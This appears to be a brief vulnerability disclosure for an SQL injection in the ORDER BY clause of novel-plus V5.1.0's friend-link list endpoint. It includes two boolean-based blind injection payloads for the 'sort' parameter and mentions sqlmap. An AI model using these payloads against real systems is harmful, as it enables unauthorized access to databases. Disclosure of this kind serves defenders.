



# SQL injection vulnerability in **novel-plus** V5.1.0.

path：\novel-admin\src\main\resources\mybatis\novel\FriendLinkMapper.xml

The `FriendLinkMapper.xml` mapping file contains unsafe SQL statements.：order by

Function point: FriendLinkController     /novel/friendLink/list

![image-20250406142623545](img/image-20250406142623545.png)

![image-20250406142652050](img/image-20250406142652050.png)

prove：sort=(SELECT+(CASE+WHEN+(9188%3d9188)+THEN+''+ELSE+(SELECT+1917+UNION+SELECT+1037)+END))

![image-20250406142533161](img/image-20250406142533161.png)

sort=(SELECT+(CASE+WHEN+(9188%3d9198)+THEN+''+ELSE+(SELECT+1917+UNION+SELECT+1037)+END))

![image-20250406142549556](img/image-20250406142549556.png)

use sqlmap

![image-20250406143140314](img/image-20250406143140314.png)
